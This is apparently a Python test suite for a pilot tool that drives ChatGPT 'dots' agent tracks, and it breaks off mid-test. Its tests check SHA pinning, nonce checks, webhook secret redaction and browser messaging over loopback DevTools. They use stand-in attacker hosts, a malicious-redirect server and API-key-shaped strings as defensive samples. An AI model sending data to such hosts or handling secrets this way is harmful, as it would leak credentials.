#!/usr/bin/env python3
"""Standard-library tests for tools/dots_pilot.py."""

import argparse
import base64
import contextlib
import datetime
import fcntl
import hashlib
import http.server
import io
import json
import os
import pathlib
import re
import shlex
import shutil
import signal
import socket
import sqlite3
import stat
import subprocess
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET
from unittest import mock

TOOLS_DIR = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, TOOLS_DIR)
import dots_pilot as dp
import dots as dots_tool  # argv_for: how dots.py watch fills the pilot's hook templates


def run_pilot(args, pilot_dir, env_extra=None, stdin_text=None):
    cmd = [sys.executable, os.path.join(TOOLS_DIR, "dots_pilot.py"), "--pilot-dir", pilot_dir] + list(args)
    env = dict(os.environ)
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    if env_extra:
        env.update(env_extra)
    return subprocess.run(cmd, env=env, input=stdin_text, capture_output=True, text=True, timeout=60)


def _read_json(path):
    return json.loads(pathlib.Path(path).read_text(encoding="utf-8"))


def _write_json(path, obj):
    pathlib.Path(path).write_text(json.dumps(obj, ensure_ascii=False, indent=1) + "\n", encoding="utf-8")


def _append_cmd(log_path):
    """argv that appends its {text} to log_path, one line per call: a chat or notify transport a test can read."""
    return [sys.executable, "-c", "import sys; open(sys.argv[1], 'a').write(sys.argv[2] + '\\n')", log_path, "{text}"]


def _lines(path):
    return pathlib.Path(path).read_text(encoding="utf-8").splitlines() if os.path.exists(path) else []


class _FakeDaemonHTTP(http.server.BaseHTTPRequestHandler):
    """A daemon's MCP initialize (standing instructions read from server.served_path) and a browser's DevTools
    /json/version, each the shape the pilot reads."""

    def do_POST(self):
        self.rfile.read(int(self.headers.get("Content-Length") or 0))
        text = pathlib.Path(self.server.served_path).read_text(encoding="utf-8")
        self._send({"jsonrpc": "2.0", "id": 1, "result": {
            "instructions": "Built-in connector rules.\n\n" + dp.WGPT_STANDING_MARKER + "\n" + text}})

    def do_GET(self):
        if self.path == "/json/version":
            self._send({"Browser": "Chrome/140.0", "webSocketDebuggerUrl": "ws://127.0.0.1/devtools/browser/x"})
        else:
            self.send_error(404)

    def _send(self, doc):
        body = json.dumps(doc).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


class DotsPilotTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="dots_pilot_test_")
        self.pilot_dir = os.path.join(self.tmp, "pilot")
        self.ops_base = os.path.join(self.tmp, "ops")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_init_presets_permissions_sha_pin_and_doctor(self):
        res = run_pilot([
            "init", "--dot", "DOT-A", "--project", "kice",
            "--ops-base", self.ops_base, "--preset", "research-3track",
        ], self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)
        self.assertIn("PILOT_INIT", res.stdout)
        self.assertEqual(stat.S_IMODE(os.stat(self.pilot_dir).st_mode), 0o700)

        cfg_path = os.path.join(self.pilot_dir, "config.json")
        self.assertEqual(stat.S_IMODE(os.stat(cfg_path).st_mode), 0o600)
        cfg = _read_json(cfg_path)
        self.assertEqual(cfg["preset"], "research-3track")
        self.assertEqual([t["track"] for t in cfg["tracks"]], ["research", "ontology", "authoring"])
        expected_sha = hashlib.sha256(pathlib.Path(os.path.join(TOOLS_DIR, "dots.py")).read_bytes()).hexdigest()
        self.assertEqual(cfg["dots_sha256"], expected_sha)

        # Contracts initialized inside ops_base without external AI tokens
        for tr in ("research", "ontology", "authoring"):
            self.assertTrue(os.path.isfile(os.path.join(self.ops_base, "loops", "DOT-A", f"{tr}.contract.json")))

        # Zero personal AI tokens anywhere in config
        cfg_txt = pathlib.Path(cfg_path).read_text(encoding="utf-8")
        self.assertNotIn("sk-", cfg_txt)

        doc = run_pilot(["doctor"], self.pilot_dir)
        self.assertEqual(doc.returncode, 0, doc.stdout + doc.stderr)
        self.assertIn("DOCTOR PASS dots_py_pin", doc.stdout)

        # ux-ui-impl-3track preset initialization works cleanly too
        pilot2 = os.path.join(self.tmp, "pilot2")
        ops2 = os.path.join(self.tmp, "ops2")
        res2 = run_pilot(["init", "--dot", "DOT-B", "--project", "rem", "--ops-base", ops2, "--preset", "ux-ui-impl-3track"], pilot2)
        self.assertEqual(res2.returncode, 0, res2.stderr)
        for tr in ("ux-research", "ui-research", "skill-impl"):
            self.assertTrue(os.path.isfile(os.path.join(ops2, "loops", "DOT-B", f"{tr}.contract.json")))

        # Doctor fails if config.json perms become 0o644
        os.chmod(cfg_path, 0o644)
        bad_doc = run_pilot(["doctor"], self.pilot_dir)
        self.assertEqual(bad_doc.returncode, 2)
        self.assertIn("FAIL config_json", bad_doc.stdout)
        os.chmod(cfg_path, 0o600)

        # Aside validation refuses non-chatgpt dots URLs and non-loopback CDP
        with self.assertRaises(ValueError):
            dp._validate_aside_target("https://evil.example.com/dots/123")
        with self.assertRaises(ValueError):
            dp._validate_cdp_url("http://192.168.1.50:9222")

    def test_doctor_keeps_the_rule_block_in_the_dots_own_instructions(self):
        from test_dots import DOT_LINK, DOT_UUID, PROFILE_A, aside_state, fake_aside
        res = run_pilot(["init", "--dot", "DOT-A", "--project", "kice", "--ops-base", self.ops_base,
                         "--preset", "research-3track"], self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)
        doc = run_pilot(["doctor", "--json"], self.pilot_dir)
        # No chat link in dots.json: nothing to check.
        self.assertNotIn("dot_rules", [c["check"] for c in json.loads(doc.stdout)["checks"]])
        _write_json(os.path.join(self.ops_base, "dots.json"), {"v": 1, "dots": [{"id": "DOT-A", "url": DOT_LINK}]})
        env = fake_aside(self.tmp, {PROFILE_A: {"connected": True, "dot": DOT_UUID, "text": "own words"}})
        doc = run_pilot(["doctor", "--json"], self.pilot_dir, env_extra=env)

        def dot_rules_check(proc):
            return [(c["ok"], c["detail"].split()[:2]) for c in json.loads(proc.stdout)["checks"] if c["check"] == "dot_rules"]

        self.assertEqual(dot_rules_check(doc), [(True, ["DOT-A", "added"])])
        self.assertTrue(aside_state(env)["profiles"][PROFILE_A]["text"].startswith("own words\n\n"))
        again = run_pilot(["doctor", "--json"], self.pilot_dir, env_extra=env)
        self.assertEqual(dot_rules_check(again), [(True, ["DOT-A", "unchanged"])])
        self.assertEqual(len([c for c in aside_state(env)["calls"] if c[1] == "write"]), 1)
        env["DOTS_ASIDE"] = os.path.join(self.tmp, "no-such-aside")
        lost = run_pilot(["doctor", "--json"], self.pilot_dir, env_extra=env)
        self.assertEqual(lost.returncode, 2, lost.stdout)
        self.assertEqual([ok for ok, _ in dot_rules_check(lost)], [False])
        # The owner keeps the dot out (dots.json "dot_rules": false): doctor passes and Aside is never called, not
        # even to list its profiles.
        _write_json(os.path.join(self.ops_base, "dots.json"),
                    {"v": 1, "dots": [{"id": "DOT-A", "url": DOT_LINK, "dot_rules": False}]})
        os.makedirs(os.path.join(self.tmp, "off"))
        env = fake_aside(os.path.join(self.tmp, "off"), {PROFILE_A: {"connected": True, "dot": DOT_UUID, "text": "x"}})
        off = run_pilot(["doctor", "--json"], self.pilot_dir, env_extra=env)
        self.assertEqual(dot_rules_check(off), [(True, ["DOT-A", "off"])])
        self.assertEqual((aside_state(env)["calls"], aside_state(env)["profiles"][PROFILE_A]["text"]), ([], "x"))

    def test_doctor_decides_a_dot_set_off_before_the_pinned_dots_py_runs(self):
        from test_dots import DOT_LINK, DOT_UUID, OTHER_UUID
        log = os.path.join(self.tmp, "pinned.log")
        pinned = os.path.join(self.tmp, "pinned_dots.py")
        pathlib.Path(pinned).write_text(
            "import json, sys\n"
            f"open({log!r}, 'a').write(' '.join(sys.argv[1:]) + '\\n')\n"
            "print(json.dumps({'v': 1, 'dots': [{'dot': 'DOT-A', 'state': 'added', 'pin': 'p', 'sha': 's'}]}))\n",
            encoding="utf-8")
        cfg = {"dot": "DOT-A", "dots_sha256": hashlib.sha256(pathlib.Path(pinned).read_bytes()).hexdigest()}
        os.makedirs(self.ops_base)
        dots_json = os.path.join(self.ops_base, "dots.json")

        def doctor():
            checks = []
            dp._doctor_dot_rules(cfg, pinned, self.ops_base, lambda name, ok, detail: checks.append((name, ok)))
            runs = pathlib.Path(log).read_text(encoding="utf-8").splitlines() if os.path.exists(log) else []
            if os.path.exists(log):
                os.remove(log)
            return checks, len(runs)

        alias = f"https://chatgpt.com/dots/{DOT_UUID}"
        cases = [
            ("own id off", [{"id": "DOT-A", "url": DOT_LINK, "dot_rules": False}], ([("dot_rules", True)], 0)),
            ("same account off", [{"id": "DOT-X", "url": alias, "dot_rules": False}, {"id": "DOT-A", "url": DOT_LINK}],
             ([("dot_rules", True)], 0)),
            ("on", [{"id": "DOT-A", "url": DOT_LINK},
                    {"id": "DOT-Y", "url": f"https://chatgpt.com/dots/{OTHER_UUID}", "dot_rules": False}],
             ([("dot_rules", True)], 1)),
        ]
        for name, dots, expected in cases:
            with self.subTest(name):
                _write_json(dots_json, {"v": 1, "dots": dots})
                self.assertEqual(doctor(), expected)
        # A dots.json the pilot cannot read: the check fails and the pinned dots.py does not run.
        os.remove(dots_json)
        os.mkdir(dots_json)
        self.assertEqual(doctor(), ([("dot_rules", False)], 0))

    def test_while_doctor_runs_an_older_pinned_dots_py_init_waits_to_set_a_dot_off(self):
        # [r2-4] The pinned dots.py may be older than the setting and the lock. doctor holds the dots.json lock from
        # its off check to the end of that run, so init cannot set the dot off while the old dots.py is writing.
        from test_dots import DOT_LINK, OLD_DOTS_PY, race_init_off
        pinned = os.path.join(self.tmp, "old_dots.py")
        pathlib.Path(pinned).write_text(OLD_DOTS_PY, encoding="utf-8")
        cfg = {"dot": "DOT-A", "dots_sha256": hashlib.sha256(pathlib.Path(pinned).read_bytes()).hexdigest()}
        os.makedirs(self.ops_base)
        _write_json(os.path.join(self.ops_base, "dots.json"), {"v": 1, "dots": [{"id": "DOT-A", "url": DOT_LINK}]})
        checks = []
        waited, at_write, rc, err = race_init_off(
            lambda: dp._doctor_dot_rules(cfg, pinned, self.ops_base, lambda name, ok, detail: checks.append((name, ok))),
            self.ops_base, {"DOTS_DOT_RULES_DIR": os.path.join(self.tmp, "init-backups")})
        self.assertEqual((waited, at_write, rc), (True, "on", 0), err)
        self.assertEqual(checks, [("dot_rules", True)])
        self.assertIs(_read_json(os.path.join(self.ops_base, "dots.json"))["dots"][0]["dot_rules"], False)

    def test_nonce_sentinel_rejects_forgery_and_once_dispatches_with_cooldown(self):
        chat_log = os.path.join(self.tmp, "chat.log")
        notify_log = os.path.join(self.tmp, "notify.log")
        chat_cmd = [sys.executable, "-c", "import pathlib, sys; p=pathlib.Path(sys.argv[1]); p.write_text((p.read_text() if p.exists() else '') + sys.argv[2] + '\\n')", chat_log, "{text}"]
        notify_cmd = [sys.executable, "-c", "import pathlib, sys; p=pathlib.Path(sys.argv[1]); p.write_text((p.read_text() if p.exists() else '') + sys.argv[2] + '\\n')", notify_log, "{text}"]

        res = run_pilot([
            "init", "--dot", "DOT-A", "--project", "kice",
            "--ops-base", self.ops_base, "--preset", "generic",
            "--chat-transport", "command", "--chat-cmd", json.dumps(chat_cmd),
            "--notify-mode", "command", "--notify-cmd", json.dumps(notify_cmd),
            "--cooldown-min", "15",
        ], self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)

        # Direct sentinel without active nonce fails loudly
        forged = run_pilot(["sentinel", "--nonce", "deadbeef", "--kind", "fill", "--dot", "DOT-A"], self.pilot_dir)
        self.assertEqual(forged.returncode, 2)

        # Make the track idle past 15m AND roster underfilled -> both LOOP_IDLE and UNDERFILLED hit fill sentinel cleanly (no missing=project)
        spath = os.path.join(self.ops_base, "loops", "DOT-A", "work.state.json")
        st = _read_json(spath)
        st["last_activity_at"] = "2020-01-01T00:00:00Z"
        _write_json(spath, st)
        _write_json(os.path.join(self.ops_base, "live", "DOT-A", "roster.json"), {
            "coordinator": "lead", "slots_total": 2, "slots_unassigned": 1,
            "actors": [{"agent": "lead", "role": "coordinator", "occupies_slot": True, "slot_state": "working"}],
        })

        # Ensure fill_after_min=0 triggers UNDERFILLED on immediate scan via pre-seeded capacity record
        ws_path = os.path.join(self.pilot_dir, "watch-state.json")
        _write_json(ws_path, {
            "v": 1, "messages": {}, "agents": {}, "roster": {}, "vm": {}, "churn": {},
            "capacity": {"DOT-A": {"since": "2020-01-01T00:00:00Z"}}, "loops": {},
        })

        o1 = run_pilot(["once", "--verbose"], self.pilot_dir)
        self.assertEqual(o1.returncode, 0, o1.stdout + o1.stderr)
        self.assertNotIn("missing=project", o1.stdout)
        self.assertIn("PILOT_TICK dot=DOT-A wakes=2", o1.stdout)
        self.assertFalse(os.path.exists(os.path.join(self.pilot_dir, "active_nonce.json")))
        chat_lines = pathlib.Path(chat_log).read_text(encoding="utf-8").splitlines()
        self.assertEqual(len(chat_lines), 1)
        self.assertIn("PILOT_WAKE dot=DOT-A project=kice", chat_lines[0])
        self.assertIn("LOOP_IDLE", chat_lines[0])
        self.assertIn("UNDERFILLED", chat_lines[0])

        # Second immediate tick respects wake cooldown even if watch-state resets, and posts heartbeat once (not repeated on third tick)
        ws = _read_json(ws_path)
        ws["loops"] = {}
        ws["capacity"] = {"DOT-A": {"since": "2020-01-01T00:00:00Z"}}
        _write_json(ws_path, ws)
        o2 = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(o2.returncode, 0, o2.stderr)
        self.assertIn("PILOT_WAKE_COOLDOWN", o2.stdout)
        lines2 = pathlib.Path(chat_log).read_text(encoding="utf-8").splitlines()
        self.assertEqual(len(lines2), 2)
        self.assertIn("[PILOT_HEARTBEAT dot=DOT-A project=kice]", lines2[1])
        o3 = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(o3.returncode, 0, o3.stderr)
        self.assertEqual(len(pathlib.Path(chat_log).read_text(encoding="utf-8").splitlines()), 2)

    def test_daemon_heal_opt_in_cooldown_flock_and_webhook_redaction(self):
        sessions_root = os.path.join(self.tmp, "daemon", "sessions", "sess-1")
        os.makedirs(sessions_root, exist_ok=True)
        ev_file = os.path.join(sessions_root, "events.jsonl")
        real_rejection = (
            'Rejected exec call: `cmd`: CreateProcess { message: '
            '"too many retained terminal sessions (limit 64); close one before starting another" }'
        )
        pathlib.Path(ev_file).write_text(json.dumps({
            "ts": dp._now_iso(),
            "type": "tool_result",
            "call": {"outcome": "tool_rejected", "result": {"text": real_rejection}},
        }) + "\n", encoding="utf-8")

        heal_log = os.path.join(self.tmp, "heal.log")
        heal_cmd = [sys.executable, "-c", "import pathlib, sys; p=pathlib.Path(sys.argv[1]); p.write_text((p.read_text() if p.exists() else '') + 'healed\\n')", heal_log]

        res_init = run_pilot([
            "init", "--dot", "DOT-A", "--project", "p",
            "--ops-base", self.ops_base, "--preset", "generic",
        ], self.pilot_dir)
        self.assertEqual(res_init.returncode, 0, res_init.stderr)

        cfg_path = os.path.join(self.pilot_dir, "config.json")
        cfg = _read_json(cfg_path)
        cfg["chat"]["board_heartbeat_min"] = 0
        cfg["daemon_health"] = {
            "enabled": True,
            "heal": False,
            "heal_cmd": heal_cmd,
            "heal_cooldown_min": 15,
            "sessions_dir": os.path.dirname(sessions_root),
            "activity_paths": [],
        }
        _write_json(cfg_path, cfg)

        # Disabled heal never invokes heal_cmd even on retained_limit_hit; empty activity_paths must not fabricate app.log error
        o1 = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(o1.returncode, 0, o1.stdout + o1.stderr)
        self.assertNotIn("PILOT_MONITOR_WARN", o1.stdout)
        self.assertIn("PILOT_DAEMON_LIMIT dot=DOT-A healed=false detail=heal_disabled", o1.stdout)
        self.assertFalse(os.path.exists(heal_log))
        mon_state_path = os.path.join(self.pilot_dir, "monitor-state.json")
        self.assertTrue(os.path.isfile(mon_state_path))
        self.assertEqual(_read_json(mon_state_path)["errors"], [])

        # Enabling heal runs heal_cmd once, then cooldown blocks immediate repeat
        cfg["daemon_health"]["heal"] = True
        _write_json(cfg_path, cfg)
        o2 = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(o2.returncode, 0, o2.stderr)
        self.assertIn("PILOT_DAEMON_LIMIT dot=DOT-A healed=true detail=exit=0", o2.stdout)
        self.assertEqual(pathlib.Path(heal_log).read_text(encoding="utf-8").splitlines(), ["healed"])

        o3 = run_pilot(["once"], self.pilot_dir)
        self.assertIn("PILOT_DAEMON_LIMIT dot=DOT-A healed=false detail=cooldown_active", o3.stdout)
        self.assertEqual(len(pathlib.Path(heal_log).read_text(encoding="utf-8").splitlines()), 1)

        # Overlapping flock holder skips cleanly
        lock_fd = os.open(os.path.join(self.pilot_dir, "pilot.lock"), os.O_RDWR | os.O_CREAT, 0o600)
        try:
            fcntl.flock(lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
            o_locked = run_pilot(["once"], self.pilot_dir)
            self.assertEqual(o_locked.returncode, 0)
            self.assertIn("PILOT_SKIP reason=pilot_locked", o_locked.stdout)
        finally:
            os.close(lock_fd)

        # Webhook notify rejects plaintext HTTP, accepts mock HTTPS, and redacts secrets
        cfg["notify"] = {"mode": "webhook", "webhook_url_env": "TEST_PILOT_HOOK"}
        with mock.patch.dict(os.environ, {"TEST_PILOT_HOOK": "http://insecure.example.com/hook"}):
            ok_w, det_w = dp._send_notification(cfg, "TEST", "body")
            self.assertFalse(ok_w)
            self.assertIn("https://", det_w)

        captured_payload = {}

        class _FakeResp:
            status = 200
            def __enter__(self): return self
            def __exit__(self, *a): return False

        def fake_urlopen(req, timeout=10):
            captured_payload["body"] = json.loads(req.data.decode("utf-8"))
            return _FakeResp()

        with mock.patch.dict(os.environ, {"TEST_PILOT_HOOK": "https://hooks.example.com/services/mock"}):
            with mock.patch.object(dp, "_open_https_no_redirect", side_effect=fake_urlopen):
                ok_s, det_s = dp._send_notification(
                    cfg,
                    "ALERT",
                    "leak sk-secret1234567890 sk-proj-abc1234567890 sk-ant-xyz1234567890 OPENAI_API_KEY=tokval1234 here",
                )
        self.assertTrue(ok_s, det_s)
        body_txt = captured_payload["body"]["text"]
        for leaked in ("sk-secret1234567890", "sk-proj-abc1234567890", "sk-ant-xyz1234567890", "tokval1234"):
            self.assertNotIn(leaked, body_txt)
        self.assertIn("[REDACTED]", body_txt)

        # _validate_webhook_url rejects empty userinfo, bad port, and whitespace; _open_https_no_redirect refuses HTTP 302 redirects
        for bad_u in ("https://user:pass@evil.example/hook", "https://:@evil.example/hook", "https://evil.example:badport/hook", "https://evil.example/\nhook"):
            ok_u, _ = dp._validate_webhook_url(bad_u)
            self.assertFalse(ok_u, bad_u)

        redir_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        redir_sock.bind(("127.0.0.1", 0))
        redir_sock.listen(2)
        redir_port = redir_sock.getsockname()[1]

        def serve_redir():
            with contextlib.suppress(OSError):
                conn, _ = redir_sock.accept()
                with conn:
                    conn.recv(4096)
                    conn.sendall(
                        b"HTTP/1.1 302 Found\r\nLocation: https://evil.example/stolen\r\nContent-Length: 0\r\n\r\n"
                    )

        import contextlib
        rth = threading.Thread(target=serve_redir, daemon=True)
        rth.start()
        try:
            req = urllib.request.Request(f"http://127.0.0.1:{redir_port}/hook", data=b"{}", method="POST")
            with self.assertRaises(urllib.error.HTTPError) as ctx:
                dp._open_https_no_redirect(req, timeout=3)
            self.assertEqual(ctx.exception.code, 302)
            self.assertIn("redirect refused", str(ctx.exception))
        finally:
            redir_sock.close()
            rth.join(timeout=2.0)

    def test_render_service_and_loopback_cdp_aside(self):
        run_pilot(["init", "--dot", "REM17", "--project", "p", "--ops-base", self.ops_base], self.pilot_dir)
        plist_res = run_pilot(["render-service", "--target", "launchd", "--interval", "120"], self.pilot_dir)
        self.assertEqual(plist_res.returncode, 0, plist_res.stderr)
        root = ET.fromstring(plist_res.stdout)
        self.assertEqual(root.tag, "plist")
        self.assertIn("com.dotomation.pilot.rem17", plist_res.stdout)

        sysd_res = run_pilot(["render-service", "--target", "systemd", "--interval", "120"], self.pilot_dir)
        self.assertEqual(sysd_res.returncode, 0, sysd_res.stderr)
        self.assertIn("[Unit]", sysd_res.stdout)
        self.assertIn("[Service]", sysd_res.stdout)
        self.assertIn("run --interval 120", sysd_res.stdout)

        # Mock loopback CDP server (/json/list + minimal RFC 6455 WebSocket upgrade + Runtime.evaluate)
        received_rpc = {}
        srv_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv_sock.bind(("127.0.0.1", 0))
        srv_sock.listen(4)
        port = srv_sock.getsockname()[1]
        stop_flag = threading.Event()

        def serve():
            srv_sock.settimeout(0.2)
            while not stop_flag.is_set():
                try:
                    conn, _ = srv_sock.accept()
                except socket.timeout:
                    continue
                except OSError:
                    break
                with conn:
                    conn.settimeout(2.0)
                    data = b""
                    while b"\r\n\r\n" not in data:
                        chunk = conn.recv(4096)
                        if not chunk:
                            break
                        data += chunk
                    head = data.decode("latin-1")
                    if head.startswith("GET /json/list "):
                        body = json.dumps([{
                            "type": "page",
                            "url": "https://chatgpt.com/dots/test-room",
                            "webSocketDebuggerUrl": f"ws://127.0.0.1:{port}/devtools/page/1",
                        }]).encode("utf-8")
                        conn.sendall(
                            b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: "
                            + str(len(body)).encode("ascii") + b"\r\n\r\n" + body
                        )
                    elif "Upgrade: websocket" in head:
                        key_line = [ln for ln in head.splitlines() if ln.lower().startswith("sec-websocket-key:")][0]
                        ws_key = key_line.split(":", 1)[1].strip()
                        accept = base64.b64encode(
                            hashlib.sha1((ws_key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode("ascii")).digest()
                        ).decode("ascii")
                        conn.sendall((
                            "HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\n"
                            f"Connection: Upgrade\r\nSec-WebSocket-Accept: {accept}\r\n\r\n"
                        ).encode("ascii"))
                        buf = bytearray(data.split(b"\r\n\r\n", 1)[1])
                        op, payload = dp._ws_recv_frame(conn, buf)
                        received_rpc["op"] = op
                        received_rpc["msg"] = json.loads(payload.decode("utf-8"))
                        reply = json.dumps({"id": 1, "result": {"result": {"value": {"ok": True, "method": "button"}}}}).encode("utf-8")
                        hdr = bytearray([0x81])
                        if len(reply) < 126:
                            hdr.append(len(reply))
                        else:
                            hdr.append(126)
                            hdr.extend(len(reply).to_bytes(2, "big"))
                        conn.sendall(bytes(hdr) + reply)

        th = threading.Thread(target=serve, daemon=True)
        th.start()
        try:
            out = dp._cdp_send_aside(f"http://127.0.0.1:{port}", "https://chatgpt.com/dots/test-room", "Wake REM17 tracks", timeout=5)
            self.assertEqual(out["ok"], True)
            self.assertEqual(received_rpc["msg"]["method"], "Runtime.evaluate")
            self.assertIn("Wake REM17 tracks", received_rpc["msg"]["params"]["expression"])
        finally:
            stop_flag.set()
            srv_sock.close()
            th.join(timeout=2.0)

    def test_config_inherit_loop_status_monitor_pin_symlink_and_nonce_security(self):
        # 1) init --config inherits dot/project/preset/keep_full and pins monitor_sha256
        example_cfg = os.path.join(TOOLS_DIR, "dots-pilot.example.json")
        mon_copy = os.path.join(self.tmp, "mon_copy.py")
        shutil.copy2(os.path.join(TOOLS_DIR, "dots_monitor.py"), mon_copy)
        expected_mon_sha = hashlib.sha256(pathlib.Path(mon_copy).read_bytes()).hexdigest()

        tmp_pilot_ctx = None
        pilot_path = self.pilot_dir
        if os.path.isdir("/tmp"):
            tmp_pilot_ctx = tempfile.TemporaryDirectory(dir="/tmp", prefix="dots_pilot_sys_")
            pilot_path = os.path.join(tmp_pilot_ctx.name, "pilot")
        try:
            res = run_pilot([
                "init", "--config", example_cfg,
                "--ops-base", self.ops_base,
                "--dots-monitor-py", mon_copy,
            ], pilot_path)
            self.assertEqual(res.returncode, 0, res.stdout + res.stderr)

            resolved_pilot = os.path.join(os.path.realpath(tmp_pilot_ctx.name), "pilot") if tmp_pilot_ctx else pilot_path
            cfg_path = os.path.join(resolved_pilot, "config.json")
            cfg = _read_json(cfg_path)
            self.assertEqual(cfg["dot"], "DOT-A")
            self.assertEqual(cfg["project"], "example-proj")
            self.assertEqual(cfg["preset"], "research-3track")
            self.assertTrue(cfg["keep_full"])
            self.assertEqual(cfg["monitor_sha256"], expected_mon_sha)

            # macOS /tmp parent symlink resolves cleanly under doctor while leaf symlink fails
            doc = run_pilot(["doctor"], pilot_path)
            self.assertEqual(doc.returncode, 0, doc.stdout + doc.stderr)
            self.assertIn("DOCTOR PASS dots_monitor_py_pin", doc.stdout)

            leaf_link = os.path.join(self.tmp, "pilot_link")
            os.symlink(resolved_pilot, leaf_link)
            bad_leaf_doc = run_pilot(["doctor"], leaf_link)
            self.assertEqual(bad_leaf_doc.returncode, 2)
            self.assertIn("FAIL pilot_dir", bad_leaf_doc.stdout)

            # 2) once --verbose executes positional `loop status DOT-A --json`, emits PILOT_HEARTBEAT, omits nonce from argv
            o1 = run_pilot(["once", "--verbose"], pilot_path)
            self.assertEqual(o1.returncode, 0, o1.stdout + o1.stderr)
            self.assertIn("PILOT_TICK dot=DOT-A", o1.stdout)
            self.assertIn("tracks=3", o1.stdout)
            self.assertNotIn("PILOT_LOOP_STATUS_WARN", o1.stdout)
            self.assertIn("[PILOT_HEARTBEAT dot=DOT-A project=example-proj]", o1.stdout)
            self.assertNotIn("--nonce", o1.stdout)

            # status --json reports all 3 initialized tracks and monitor_pin_ok=True
            st_proc = run_pilot(["status", "--json"], pilot_path)
            self.assertEqual(st_proc.returncode, 0, st_proc.stderr)
            st_doc = json.loads(st_proc.stdout)
            self.assertEqual(len(st_doc["tracks"]), 3)
            self.assertTrue(st_doc["monitor_pin_ok"])

            # 3) consecutive_blocks >= 3 triggers TRACK_BLOCKED notification
            notify_log = os.path.join(self.tmp, "blocked_notify.log")
            notify_cmd = [sys.executable, "-c", "import pathlib, sys; p=pathlib.Path(sys.argv[1]); p.write_text((p.read_text() if p.exists() else '') + sys.argv[2] + '\\n')", notify_log, "{text}"]
            cfg["notify"] = {"mode": "command", "command": notify_cmd}
            _write_json(cfg_path, cfg)
            rstate_path = os.path.join(self.ops_base, "loops", "DOT-A", "research.state.json")
            rstate = _read_json(rstate_path)
            rstate["consecutive_blocks"] = 3
            _write_json(rstate_path, rstate)
            o_blk = run_pilot(["once"], pilot_path)
            self.assertEqual(o_blk.returncode, 0, o_blk.stdout + o_blk.stderr)
            self.assertIn("TRACK_BLOCKED DOT-A/research", pathlib.Path(notify_log).read_text(encoding="utf-8"))

            # 4) Tampered or symlinked dots_monitor.py triggers pin failure and is NOT executed
            pathlib.Path(mon_copy).write_text(pathlib.Path(mon_copy).read_text(encoding="utf-8") + "\nraise RuntimeError('TAMPERED')\n", encoding="utf-8")
            bad_mon_doc = run_pilot(["doctor"], pilot_path)
            self.assertEqual(bad_mon_doc.returncode, 2)
            self.assertIn("FAIL dots_monitor_py_pin", bad_mon_doc.stdout)
            o_tamper = run_pilot(["once"], pilot_path)
            self.assertEqual(o_tamper.returncode, 0, o_tamper.stdout + o_tamper.stderr)
            self.assertIn("PILOT_MONITOR_WARN", o_tamper.stdout)
            self.assertIn("sha256 mismatch", o_tamper.stdout)
            self.assertNotIn("TAMPERED", o_tamper.stdout + o_tamper.stderr)

            mon_link = os.path.join(self.tmp, "mon_link.py")
            os.symlink(mon_copy, mon_link)
            cfg["dots_monitor_py"] = mon_link
            _write_json(cfg_path, cfg)
            o_link = run_pilot(["once"], pilot_path)
            self.assertIn("PILOT_MONITOR_WARN", o_link.stdout)
            self.assertIn("refusing symlink", o_link.stdout)

            # 5) Expired nonce & dead owner PID are rejected even with matching nonce string
            nonce_path = os.path.join(resolved_pilot, "active_nonce.json")
            _write_json(nonce_path, {"nonce": "abc12345", "t": "2020-01-01T00:00:00Z", "pid": os.getpid()})
            os.chmod(nonce_path, 0o600)
            exp_res = run_pilot(["sentinel", "--kind", "wake", "--dot", "DOT-A"], pilot_path, env_extra={"DOTS_PILOT_SENTINEL_NONCE": "abc12345"})
            self.assertEqual(exp_res.returncode, 2)
            self.assertIn("expired", exp_res.stderr)

            _write_json(nonce_path, {"nonce": "abc12345", "t": dp._now_iso(), "pid": 99999999})
            os.chmod(nonce_path, 0o600)
            dead_res = run_pilot(["sentinel", "--kind", "wake", "--dot", "DOT-A"], pilot_path, env_extra={"DOTS_PILOT_SENTINEL_NONCE": "abc12345"})
            self.assertEqual(dead_res.returncode, 2)
            self.assertIn("not alive", dead_res.stderr)

            # 6) Pin-downgrade protection rejects missing/null monitor_sha256 and dots_sha256
            cfg_null_mon = dict(cfg)
            cfg_null_mon["dots_monitor_py"] = mon_copy
            cfg_null_mon["monitor_sha256"] = None
            _write_json(cfg_path, cfg_null_mon)
            doc_null_mon = run_pilot(["doctor"], pilot_path)
            self.assertEqual(doc_null_mon.returncode, 2)
            self.assertIn("FAIL dots_monitor_py_pin", doc_null_mon.stdout)
            once_null_mon = run_pilot(["once"], pilot_path)
            self.assertEqual(once_null_mon.returncode, 0, once_null_mon.stdout + once_null_mon.stderr)
            self.assertIn("PILOT_MONITOR_WARN", once_null_mon.stdout)
            self.assertNotIn("TAMPERED", once_null_mon.stdout + once_null_mon.stderr)

            cfg_null_dots = dict(cfg_null_mon)
            cfg_null_dots["dots_sha256"] = None
            _write_json(cfg_path, cfg_null_dots)
            doc_null_dots = run_pilot(["doctor"], pilot_path)
            self.assertEqual(doc_null_dots.returncode, 2)
            self.assertIn("FAIL dots_py_pin", doc_null_dots.stdout)
            once_null_dots = run_pilot(["once"], pilot_path)
            self.assertEqual(once_null_dots.returncode, 2)
            self.assertIn("PILOT_ERROR dots_sha256 missing or invalid", once_null_dots.stdout)

            # init without --force must reject corrupted existing config.json pin
